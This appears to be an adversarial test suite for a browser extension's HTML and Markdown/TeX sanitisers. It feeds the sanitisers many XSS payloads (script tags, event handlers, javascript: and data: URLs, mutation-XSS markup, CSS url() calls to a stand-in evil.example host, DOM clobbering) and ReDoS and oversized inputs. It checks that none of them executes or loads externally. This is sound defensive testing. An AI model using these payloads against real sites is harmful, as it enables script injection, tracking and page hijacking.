// Attacks on the two places where text from outside becomes page content inside an
// extension page: the reading view (lib/arxivhtml.js, fed with arXiv's HTML) and the
// answers of the Ask panel (lib/mdlite.js, fed with a model's Markdown and TeX).
//
// Everything is run inside reader.html of the real extension. Each hostile document is
// cleaned, put into the live page, and then inspected: no script may have run, nothing
// may point outside, and nothing may take longer than a reader would wait.
import { launch, EXT } from './harness.mjs';
import { check, finding, finish, within, rng, sleep } from './adv-lib.mjs';

const EXT_ID = 'kcajdahfdkanakhimcoclllbdkmmdfgf';
const mainBrowser = await launch();
const browser = mainBrowser;
await browser.installExtension(EXT);
const PAGE_URL = 'https://arxiv.org/html/1706.03762v7';

const requests = [];
async function openReader(label, browser = mainBrowser) {
  // Chrome reports every inline handler it refuses, already while the hostile text is being
  // parsed into an inert document. Those reports are the script policy working, so they
  // are not printed; whether a script ran is checked directly.
  const page = await browser.newPage();
  page.on('pageerror', (e) => console.log(`[${label}] PAGE ERROR: ${e.message}`));
  page.on('dialog', (d) => { d.dismiss().catch(() => {}); });
  page.on('request', (r) => { if (!r.url().startsWith('chrome-extension://') && !r.url().startsWith('data:')) requests.push(r.url()); });
  await page.goto(`chrome-extension://${EXT_ID}/reader/reader.html`);
  await page.evaluate(async (pageUrl) => {
    window.__xss = 0;
    window.alert = () => { window.__xss++; };
    window.ax = await import('/lib/arxivhtml.js');
    window.md = await import('/lib/mdlite.js');

    // What a cleaned article may contain. Anything else is reported.
    const NEVER = new Set(['script', 'style', 'link', 'meta', 'base', 'iframe', 'frame', 'frameset', 'object', 'embed', 'applet', 'form', 'input', 'button', 'select', 'textarea',
      'dialog', 'audio', 'video', 'canvas', 'template', 'noscript', 'portal', 'animate', 'animatemotion', 'animatetransform', 'set', 'use', 'handler', 'listener']);
    const page = new URL(pageUrl);
    window.inspect = (root) => {
      const bad = [];
      for (const el of [root, ...root.querySelectorAll('*')]) {
        const tag = el.localName.toLowerCase();
        if (NEVER.has(tag)) bad.push(`<${tag}>`);
        for (const a of el.attributes) {
          const n = a.name.toLowerCase();
          const v = a.value;
          if (n.startsWith('on')) bad.push(`${tag}[${n}]`);
          if (/^\s*(javascript|vbscript|data|blob|file|chrome|chrome-extension)\s*:/i.test(v)) bad.push(`${tag}[${n}=${v.slice(0, 40)}]`);
          if (n === 'href' || n === 'xlink:href' || n === 'src') {
            if (v.startsWith('#')) { if (!v.startsWith('#ax-')) bad.push(`${tag}[${n}=${v}]`); continue; }
            let u = null;
            try { u = new URL(v); } catch {}
            if (!u || !/^https?:$/.test(u.protocol)) bad.push(`${tag}[${n}=${v.slice(0, 60)}]`);
            else if (tag !== 'a' && !(u.origin === page.origin || u.hostname.endsWith('.arxiv.org'))) bad.push(`${tag}[${n}=${v.slice(0, 60)}] loads from another site`);
            else if (tag === 'a' && (el.getAttribute('target') !== '_blank' || !/noopener/.test(el.getAttribute('rel') || ''))) bad.push('a without noopener');
          }
          if (n === 'style' && /url|expression|@|\\|position|behavior|-moz-binding|content\s*:|z-index|pointer-events|transform|filter|var\(/i.test(v)) bad.push(`${tag}[style=${v.slice(0, 60)}]`);
          if (n === 'id' && el !== root && !v.startsWith('ax-')) bad.push(`${tag}[id=${v}]`);
          if (n === 'class' && el !== root && v.split(/\s+/).some((c) => c && !/^(ltx_|ps-)/.test(c))) bad.push(`${tag}[class=${v.slice(0, 40)}]`);
          if (['srcset', 'action', 'formaction', 'srcdoc', 'ping', 'background', 'poster', 'data', 'name', 'target', 'is'].includes(n) && !(n === 'target' && tag === 'a')) bad.push(`${tag}[${n}]`);
        }
      }
      return bad;
    };
    // Cleans one document and puts the result into the live page. → { bad, ms } | { none } | { error }
    window.attack = async (html, { keep = false } = {}) => {
      const t = performance.now();
      let made;
      try { made = window.ax.parseArticle(html, pageUrl); } catch (e) { return e?.name === 'NoReadingViewError' ? { none: true, ms: performance.now() - t } : { error: String(e?.message || e) }; }
      const ms = performance.now() - t;
      const host = document.createElement('div');
      host.appendChild(made.article);
      document.body.appendChild(host);
      await new Promise((r) => setTimeout(r, 60));
      const out = { bad: window.inspect(made.article), ms, els: made.article.querySelectorAll('*').length, text: made.article.textContent.length };
      if (!keep) host.remove();
      return out;
    };
  }, PAGE_URL);
  return page;
}

const FILL = 'Lorem ipsum dolor sit amet, consectetur adipiscing elit. '.repeat(14);
const doc = (body, head = '') => `<!doctype html><html lang="en"><head>${head}</head><body><div class="ltx_page_main"><div class="ltx_page_content"><article class="ltx_document"><h1 class="ltx_title ltx_title_document">T</h1><section class="ltx_section" id="S1"><h2 class="ltx_title">1 Intro</h2><div class="ltx_para"><p class="ltx_p">${FILL}</p>${body}</div></section></article></div></div></body></html>`;

// --- reading view: script, handlers, addresses ------------------------------------------------
const page = await openReader('render');

const VECTORS = {
  'script element': '<script>alert(1)</script><script src="https://evil.example/x.js"></script>',
  'event handlers': '<img src="x" onerror="alert(1)"><p class="ltx_p" onclick="alert(1)" onmouseover="alert(1)" onfocus="alert(1)" autofocus tabindex="0">x</p><body onload="alert(1)"><details open ontoggle="alert(1)">x</details>',
  'svg handlers and scripts': '<svg onload="alert(1)"><script>alert(1)</script><g onclick="alert(1)"><circle r="5"/></g><a xlink:href="javascript:alert(1)"><text>x</text></a><a href="javascript:alert(1)"><text>y</text></a></svg>',
  'svg animation rewriting an address': '<svg><a href="#S1"><animate attributeName="href" values="javascript:alert(1)" begin="0s" fill="freeze"/><set attributeName="xlink:href" to="javascript:alert(1)"/><text>x</text></a></svg>',
  'svg use and image pointing out': '<svg><use href="https://evil.example/x.svg#a"/><use xlink:href="data:image/svg+xml,&lt;svg id=a xmlns=\'http://www.w3.org/2000/svg\'&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;#a"/><image href="https://evil.example/t.png"/><image xlink:href="https://evil.example/t.png"/><feImage href="https://evil.example/f.png"/></svg>',
  'svg foreignObject content': '<svg class="ltx_picture" width="400"><foreignObject width="400" height="50"><iframe src="https://evil.example/"></iframe><form action="https://evil.example/"><input name="q"><button>go</button></form><body onload="alert(1)"><img src=x onerror="alert(1)"></foreignObject></svg>',
  'links with script addresses': '<a href="javascript:alert(1)">a</a><a href="JaVaScRiPt:alert(1)">b</a><a href="&#106;avascript:alert(1)">c</a><a href="java\tscript:alert(1)">d</a><a href=" javascript:alert(1)">e</a><a href="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">f</a><a href="vbscript:x">g</a><a href="blob:https://arxiv.org/x">h</a><a href="chrome-extension://kcajdahfdkanakhimcoclllbdkmmdfgf/library/library.html">i</a><a href="file:///etc/passwd">j</a><a href="//evil.example/x" target="_top">k</a>',
  'images from elsewhere': '<img src="https://evil.example/track.png"><img src="//evil.example/t.png"><img src="https://arxiv.org@evil.example/t.png"><img src="https://arxiv.org.evil.example/t.png"><img src="https://evilarxiv.org/t.png"><img src="http://arxiv.org/t.png"><img src="data:image/svg+xml,&lt;svg onload=alert(1)&gt;"><img srcset="https://evil.example/a.png 1x" src="x1.png"><picture><source srcset="https://evil.example/b.png"><img src="x2.png"></picture><img src="https://user:pass@arxiv.org/t.png">',
  'objects, frames and embeds': '<object data="https://evil.example/x.swf"></object><object type="image/svg+xml" data="https://evil.example/x.svg"></object><object type="image/png" data="javascript:alert(1)"></object><embed src="https://evil.example/x"><iframe srcdoc="&lt;script&gt;parent.alert(1)&lt;/script&gt;"></iframe><iframe src="javascript:alert(1)"></iframe><frameset><frame src="x"></frameset><portal src="https://evil.example/"></portal>',
  'base, meta and link inside the paper': '<base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css"><link rel="prefetch" href="https://evil.example/p"><img src="relative.png"><a href="relative.html">x</a>',
  'styles that reach out or cover the page': '<p class="ltx_p" style="background:url(https://evil.example/s.png)">a</p><p style="background-image:url(\'https://evil.example/s.png\')">b</p><p style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:99999;background:red">c</p><p style="width:expression(alert(1))">d</p><p style="behavior:url(x.htc);-moz-binding:url(x.xml#x)">e</p><p style="color:red;/**/background:u\\72l(https://evil.example/e)">f</p><p style="--x:url(https://evil.example/v);background:var(--x)">g</p><style>@import "https://evil.example/i.css"; * { background: url(https://evil.example/all) }</style><p style="font-family:x;src:url(https://evil.example/font)">h</p><p style="content:attr(title);pointer-events:none;transform:scale(99)">i</p>',
  'css attribute selectors cannot be planted': '<style>input[value^="a"]{background:url(https://evil.example/a)}</style><svg><style>*{fill:url(https://evil.example/s)}</style><rect width="5" height="5" style="fill:url(https://evil.example/r)" fill="url(https://evil.example/q)" filter="url(https://evil.example/f#x)" clip-path="url(https://evil.example/c#x)" mask="url(https://evil.example/m#x)"/></svg>',
  'forms and names that shadow the page': '<form id="reader" name="body" action="https://evil.example/"><input name="querySelector"><input name="remove"><input name="id"><input name="attributes"><button formaction="javascript:alert(1)">x</button></form><img name="getElementById" src="x"><img id="title" name="createElement" src="y"><a id="location" href="https://evil.example/">z</a><div id="ask-input">q</div><p id="__proto__">w</p><p id="ax-S1">dup</p>',
  'markup that changes meaning when parsed twice': '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;"></mglyph></table></mtext></math><svg></p><style><a id="</style><img src=1 onerror=alert(1)>"></svg><noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript><math><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml></math><svg><desc><![CDATA[</desc><script>alert(1)</script>]]></desc></svg><template><img src=x onerror=alert(1)></template><xmp><img src=x onerror=alert(1)></xmp><textarea><img src=x onerror=alert(1)></textarea><title><img src=x onerror=alert(1)></title><plaintext>',
  'mathml links and actions': '<math><maction actiontype="statusline#https://evil.example/" xlink:href="javascript:alert(1)"><mi>x</mi></maction><mi href="javascript:alert(1)" xlink:href="javascript:alert(1)">y</mi><mglyph src="https://evil.example/g.png" altimg="https://evil.example/alt.png"/><semantics><mi>z</mi><annotation encoding="application/x-tex">\\href{javascript:alert(1)}{z}</annotation></semantics><mtext mathcolor="red;background:url(https://evil.example/mc)" mathbackground="url(https://evil.example/mb)">t</mtext></math>',
  'media and other loaders': '<audio src="https://evil.example/a.mp3" autoplay onerror="alert(1)"></audio><video poster="https://evil.example/p.png"><source src="https://evil.example/v.mp4" onerror="alert(1)"><track src="https://evil.example/t.vtt"></video><input type="image" src="https://evil.example/i.png"><body background="https://evil.example/bg.png"><table background="https://evil.example/tb.png"><tr><td background="https://evil.example/td.png">x</td></tr></table><a ping="https://evil.example/ping" href="https://ok.example/">p</a><map name="m"><area href="javascript:alert(1)" shape="rect" coords="0,0,9,9"></map><img usemap="#m" src="u.png">',
  'custom elements and attributes with odd names': '<x-foo onclick="alert(1)" is="x-bar">x</x-foo><p is="evil-el" data-x="javascript:alert(1)" aria-label="x" xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)" xml:base="https://evil.example/" xml:lang="en" formaction="javascript:alert(1)" nonce="a" integrity="b" popovertarget="reader" contenteditable="true" draggable="true" slot="s" part="p" inert>y</p><div popover id="pop">z</div><button popovertarget="pop">open</button>',
  'the article is not what it seems': '</article><script>alert(1)</script><article class="ltx_document"><img src=x onerror=alert(1)>',
};

let anyXss = false;
for (const [name, body] of Object.entries(VECTORS)) {
  const r = await within(page.evaluate((html) => window.attack(html), doc(body)), 20000);
  const xss = await page.evaluate(() => window.__xss);
  const ok = r !== '__timeout__' && !r.error && !xss && (r.none || r.bad.length === 0);
  if (xss) anyXss = true;
  check(`reading view: ${name}`, ok, r === '__timeout__' ? 'timed out' : r.error || (xss ? 'a script ran' : (r.bad || []).slice(0, 4).join('  ')));
}
check('reading view: no script ran', !anyXss);

// A <base> in the head is honoured only for http(s), and never lets images leave the site.
{
  const r = await page.evaluate((html) => window.attack(html), doc('<img src="fig.png"><a href="next.html">n</a>', '<base href="https://evil.example/dir/">'));
  check('reading view: a hostile <base> cannot make images load from another site', !r.error && r.bad?.length === 0, (r.bad || []).join(' '));
  const r2 = await page.evaluate((html) => window.attack(html), doc('<a href="x">n</a>', '<base href="javascript:alert(1)//">'));
  check('reading view: a script address as <base> is ignored', !r2.error && r2.bad?.length === 0, (r2.bad || []).join(' '));
}

// The whole page as the "article": a hostile site answering instead of arXiv.
{
  const r = await page.evaluate((html) => window.attack(html), '<html><body class="ltx_document"><script>alert(1)</script><p onclick="alert(1)">x</p></body></html>');
  check('reading view: <body class="ltx_document"> is cleaned like any article', !r.error && (r.none || r.bad.length === 0), (r.bad || []).join(' '));
  const r2 = await page.evaluate((html) => window.attack(html), '<form class="ltx_document"><input name="firstElementChild"><input name="attributes"><input name="querySelectorAll"><img src=x onerror=alert(1)></form>');
  check('reading view: a form posing as the article is refused or cleaned', !r2.error && (r2.none || r2.bad.length === 0), r2.error || (r2.bad || []).join(' '));
}
check('reading view: nothing was requested from another site', requests.filter((u) => !/arxiv\.org/.test(u)).length === 0, requests.filter((u) => !/arxiv\.org/.test(u)).slice(0, 3).join(' '));

// --- reading view: broken and oversized documents ---------------------------------------------
{
  const cases = {
    'empty': '',
    'not html at all': '\u0000\u0001\ufffe%PDF-1.7 binary \u0000 garbage',
    'unclosed everything': `<article class="ltx_document"><section class="ltx_section"><h2 class="ltx_title">x<p><table><tr><td><svg><g><math><mrow>${FILL}`,
    'truncated mid-tag': doc(`<p class="ltx_p">ok</p><img src="fig.png" alt="`).slice(0, -30),
    'nested articles': `<article class="ltx_document"><article class="ltx_document"><article class="ltx_document">${FILL}</article></article></article>`,
    'ten megabytes of text': doc(`<p class="ltx_p">${'x'.repeat(10 * 1024 * 1024)}</p>`),
    'sixty thousand paragraphs': doc('<p class="ltx_p" style="color:red;margin:1pt">a <span class="ltx_text ltx_font_bold" id="x">b</span></p>'.repeat(60000)),
    'twenty thousand nested elements': doc(`${'<span class="ltx_text">'.repeat(20000)}deep${'</span>'.repeat(20000)}`),
    'three thousand nested tables': doc(`${'<table class="ltx_tabular"><tr><td class="ltx_td">'.repeat(3000)}x${'</td></tr></table>'.repeat(3000)}`),
    'two thousand nested sections': `<article class="ltx_document">${'<section class="ltx_section"><h2 class="ltx_title">s</h2>'.repeat(2000)}${FILL}${'</section>'.repeat(2000)}</article>`,
    'forty thousand footnotes': doc('<span class="ltx_note ltx_role_footnote"><sup class="ltx_note_mark">1</sup><span class="ltx_note_outer"><span class="ltx_note_content"><sup class="ltx_note_mark">1</sup>note</span></span></span>'.repeat(40000)),
    'one style attribute of a megabyte': doc(`<p class="ltx_p" style="${'color:red;'.repeat(100000)}">x</p>`),
    'a megabyte class attribute': doc(`<p class="${'ltx_a '.repeat(170000)}">x</p>`),
    'twenty thousand different styles': doc(Array.from({ length: 20000 }, (_, i) => `<span style="width:${i}pt;color:#${(i % 4096).toString(16).padStart(3, '0')}">x</span>`).join('')),
  };
  for (const [name, html] of Object.entries(cases)) {
    const r = await within(page.evaluate((h) => window.attack(h), html), 30000);
    const fine = r !== '__timeout__' && !r.error && (r.none || r.bad.length === 0) && r.ms < 15000;
    check(`reading view: ${name}`, fine, r === '__timeout__' ? 'no answer within 30 s' : r.error || `${Math.round(r.ms)} ms ${(r.bad || []).slice(0, 3).join(' ')}`);
    if (r === '__timeout__') break;
  }
}

// --- reading view: patterns that take forever ----------------------------------------------
//
// Each runs in a page of its own, because a page that hangs cannot be used again.
async function slowCases() {
  await slowCase(null, 'reading view: a style value built to make the border pattern backtrack', doc(`<p class="ltx_p" style="border:${'1px ('.repeat(19)}">x</p>`.repeat(2000)));
  await slowCase(null, 'reading view: a colour built to make the colour pattern backtrack', doc(`<p class="ltx_p" style="color:rgb(${'1 '.repeat(45)}">x</p>`.repeat(2000)));
  // tidy() read the height of a framed text box out of its transform with a pattern
  // whose five repeated groups could each split a run of spaces in many ways (F-03).
  const sp = ' '.repeat(90);
  const transform = `matrix(1${sp}1${sp}1${sp}1${sp}1${sp}1${sp}x`;
  const box = `<svg class="ltx_picture" width="400" height="80" viewBox="0 0 400 80"><g transform="${transform}"><foreignObject width="390" height="60"><span class="ltx_foreignobject_content">${FILL.slice(0, 200)}</span></foreignObject></g></svg>`;
  await slowCase(null, 'reading view: a framed box with a long run of spaces in its transform does not hang the page (F-03)', doc(box));

  // An SVG attribute with many unclosed "url(": the rewriting pattern rescanned to the end from each (F-04).
  await slowCase(null, 'reading view: an SVG attribute holding many unclosed url( does not hang the page (F-04)', doc(`<svg width="10" height="10"><rect width="5" height="5" fill="${'url('.repeat(60000)}"/></svg>`));
}

async function slowCase(id, name, html, { limit = 5000 } = {}) {
  // A known hang gets a browser of its own: extension pages share one process, so a page
  // that hangs would hold up every page opened after it.
  const own = id ? await launch() : null;
  if (own) await own.installExtension(EXT);
  const p = await openReader('slow', own || mainBrowser);
  const r = await within(p.evaluate((h) => window.attack(h), html), limit + 3000);
  const ok = r !== '__timeout__' && !r.error && r.ms < limit;
  (id ? finding.bind(null, id) : check)(name, ok, r === '__timeout__' ? `the page stopped answering (over ${limit + 3000} ms)` : r.error || `${Math.round(r.ms)} ms`);
  if (own) { own.process()?.kill('SIGKILL'); return; } // a hung page may never confirm a close
  await p.close().catch(() => {});
}

// --- Ask panel: Markdown ------------------------------------------------------------------------
const mdPage = await openReader('md');
await mdPage.evaluate(() => {
  const TAGS = new Set(['P', 'H1', 'H2', 'H3', 'H4', 'STRONG', 'EM', 'CODE', 'PRE', 'BLOCKQUOTE', 'UL', 'OL', 'LI', 'DIV', 'TABLE', 'THEAD', 'TBODY', 'TR', 'TH', 'TD', 'HR', 'BR', 'A', 'SPAN']);
  const ATTRS = { A: ['href', 'target', 'rel'], PRE: ['data-lang'], OL: ['start'], TH: ['data-align'], TD: ['data-align'], DIV: ['class'], SPAN: ['class', 'data-tex', 'data-display'] };
  window.mdCheck = (src) => {
    const box = document.createElement('div');
    const t = performance.now();
    box.appendChild(window.md.renderMarkdown(src));
    const ms = performance.now() - t;
    document.body.appendChild(box);
    const bad = [];
    for (const el of box.querySelectorAll('*')) {
      if (!TAGS.has(el.tagName)) bad.push(`<${el.tagName}>`);
      for (const a of el.attributes) {
        if (!(ATTRS[el.tagName] || []).includes(a.name)) bad.push(`${el.tagName}[${a.name}]`);
        if (a.name === 'href' && !/^https?:\/\//i.test(a.value)) bad.push(`href=${a.value.slice(0, 40)}`);
        if (a.name === 'class' && !/^(md-table|md-math)$/.test(a.value)) bad.push(`class=${a.value}`);
      }
    }
    box.remove();
    return { bad, ms };
  };
});
{
  const r = rng(20261203);
  const BITS = ['*', '**', '_', '__', '`', '```', '~~~', '$', '$$', '\\(', '\\)', '\\[', '\\]', '[', ']', '(', ')', '![', '<', '>', '|', '\n', '\n\n', '    ', '\t', '- ', '1. ', '> ', '# ', '---', ':', '://',
    'http://evil.example/', 'https://a.b/c?d=e&f=g', 'javascript:alert(1)', 'data:text/html,<script>alert(1)</script>', '<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<br>', '<br/>',
    '<https://x.y>', '<javascript:alert(1)>', '[x](javascript:alert(1))', '[x](<javascript:alert(1)>)', '[x](https://ok.example "t")', '[x]( data:text/html,1 )', '![a](https://evil.example/i.png)', '[![a](b)](c)',
    '\\', '\\\\', '&lt;', '&#x6a;avascript:', 'word', ' ', '\u202e', '\u0000', '\ud83d', '\ude00', '文', '|---|', '|:-:|', 'a|b', '"onmouseover="alert(1)', "' onclick='alert(1)"];
  let bad = '';
  let slow = 0;
  const N = 3000;
  for (let i = 0; i < N && !bad; i += 100) {
    const batch = Array.from({ length: 100 }, () => Array.from({ length: 1 + r.int(40) }, () => r.pick(BITS)).join(''));
    const res = await mdPage.evaluate((list) => list.map((s) => { try { return window.mdCheck(s); } catch (e) { return { bad: [`threw ${e.message}`], ms: 0 }; } }), batch);
    res.forEach((x, j) => { if (x.bad.length && !bad) bad = `${JSON.stringify(batch[j]).slice(0, 160)} → ${x.bad.slice(0, 3).join(' ')}`; if (x.ms > 500) slow++; });
  }
  check(`Markdown: ${N} random mixes of markup produce only the allowed elements and http(s) links`, !bad, bad);
  check('Markdown: none of them took more than half a second', slow === 0, `${slow} slow`);

  const big = {
    'a megabyte of stars': '*'.repeat(1 << 20),
    // (An answer is at most a few hundred kilobytes; these two grow faster than linearly beyond that.)
    'a quarter megabyte of open brackets': '['.repeat(1 << 18),
    'a quarter megabyte of "[x]("': '[x]('.repeat(1 << 16),
    'a megabyte of backticks of all lengths': Array.from({ length: 1400 }, (_, i) => '`'.repeat(i + 1)).join(' '),
    'a megabyte of dollars': '$a'.repeat(1 << 19),
    'a megabyte of "\\("': '\\('.repeat(1 << 19),
    'alternating emphasis runs': '*a_'.repeat(1 << 18),
    'two hundred thousand quote levels': '>'.repeat(200000) + 'x',
    'two hundred thousand nested lists': Array.from({ length: 3000 }, (_, i) => `${' '.repeat(i * 2)}- x`).join('\n'),
    'a table of a thousand by a thousand': `${'|a'.repeat(1000)}|\n${'|-'.repeat(1000)}|\n${`${'|b'.repeat(1000)}|\n`.repeat(1000)}`,
    'a link target with nested parentheses': `[x](${'('.repeat(50000)}`,
    'half a megabyte of "](" with one bracket open': `[${']('.repeat(1 << 18)}`,
    'a megabyte url': `https://a.b/${'c'.repeat(1 << 20)}`,
    'ten thousand urls': 'https://a.b/c '.repeat(10000),
  };
  for (const [name, src] of Object.entries(big)) {
    const res = await within(mdPage.evaluate((s) => { try { return window.mdCheck(s); } catch (e) { return { bad: [`threw ${e.message}`], ms: 0 }; } }, src), 30000);
    check(`Markdown: ${name}`, res !== '__timeout__' && !res.bad.length && res.ms < 15000, res === '__timeout__' ? 'no answer within 30 s' : `${Math.round(res.ms)} ms ${res.bad.slice(0, 2).join(' ')}`);
    if (res === '__timeout__') break;
  }
}

// --- Ask panel: TeX -----------------------------------------------------------------------------
{
  const TEX = {
    'a link to a script': '\\href{javascript:alert(1)}{click}',
    'a url command': '\\url{javascript:alert(1)}',
    'an image from elsewhere': '\\includegraphics{https://evil.example/t.png}',
    'html attributes': '\\htmlData{onclick=alert(1)}{x} \\htmlId{reader}{y} \\htmlClass{ask-send}{z} \\htmlStyle{position:fixed;top:0;left:0;width:100vw;height:100vh;background:red}{w}',
    'a macro that calls itself': '\\def\\a{\\a\\a}\\a',
    'macros that double sixty times': `${Array.from({ length: 60 }, (_, i) => `\\def\\x${String.fromCharCode(97 + (i % 26))}${Math.floor(i / 26)}{${i ? `\\x${String.fromCharCode(97 + ((i - 1) % 26))}${Math.floor((i - 1) / 26)}`.repeat(2) : 'a'}}`).join('')}`,
    'a rule a light-year wide': '\\rule{9999999999em}{9999999999em} \\kern9999999em \\hspace{1e99em}',
    'five thousand nested groups': `${'{'.repeat(5000)}x${'}'.repeat(5000)}`,
    'five thousand nested fractions': `${'\\frac{1}{'.repeat(5000)}x${'}'.repeat(5000)}`,
    'five thousand nested roots': `${'\\sqrt{'.repeat(5000)}x${'}'.repeat(5000)}`,
    'a hundred thousand superscripts': 'x^'.repeat(100000) + 'x',
    'a megabyte of text': `\\text{${'a'.repeat(1 << 20)}}`,
    'colour and unicode tricks': '\\color{red;background:url(https://evil.example/c)}x \\textcolor{expression(alert(1))}{y} \\unicode{x202e} \\char"202E \\verb|<script>alert(1)</script>|',
    'a huge matrix': `\\begin{matrix}${'a&'.repeat(300)}\\\\`.repeat(300) + '\\end{matrix}',
  };
  let worst = 0;
  for (const [name, tex] of Object.entries(TEX)) {
    const res = await within(mdPage.evaluate(async (t) => {
      const box = document.createElement('div');
      box.appendChild(window.md.renderMarkdown(`before $$${t}$$ after`));
      document.body.appendChild(box);
      const t0 = performance.now();
      await window.md.typesetMath(box);
      const ms = performance.now() - t0;
      await new Promise((r) => setTimeout(r, 30));
      const bad = [];
      for (const el of box.querySelectorAll('*')) {
        for (const a of el.attributes) {
          if (a.name.startsWith('on')) bad.push(`${el.tagName}[${a.name}]`);
          if (/^(href|src|xlink:href|action|data)$/.test(a.name)) bad.push(`${el.tagName}[${a.name}=${a.value.slice(0, 40)}]`);
          if (a.name === 'id') bad.push(`${el.tagName}[id=${a.value}]`);
          if (a.name === 'style' && /url\(|position\s*:\s*(fixed|absolute|sticky)|expression/i.test(a.value)) bad.push(`style=${a.value.slice(0, 60)}`);
          if (a.name === 'class' && /\bask-|\bbtn\b/.test(a.value)) bad.push(`class=${a.value}`);
        }
        if (/^(SCRIPT|IMG|IFRAME|A|FORM|INPUT|OBJECT|EMBED|LINK|STYLE)$/i.test(el.tagName)) bad.push(`<${el.tagName}>`);
      }
      const wide = box.scrollWidth;
      box.remove();
      return { bad, ms, wide };
    }, tex), 30000);
    if (res !== '__timeout__') worst = Math.max(worst, res.ms);
    check(`TeX: ${name}`, res !== '__timeout__' && !res.bad.length && res.ms < 8000, res === '__timeout__' ? 'no answer within 30 s' : `${Math.round(res.ms)} ms ${res.bad.slice(0, 3).join(' ')}`);
    if (res === '__timeout__') break;
  }
  check('TeX: no script ran', !(await mdPage.evaluate(() => window.__xss)));
}

await sleep(200);
await slowCases();
await browser.close().catch(() => {});
finish();
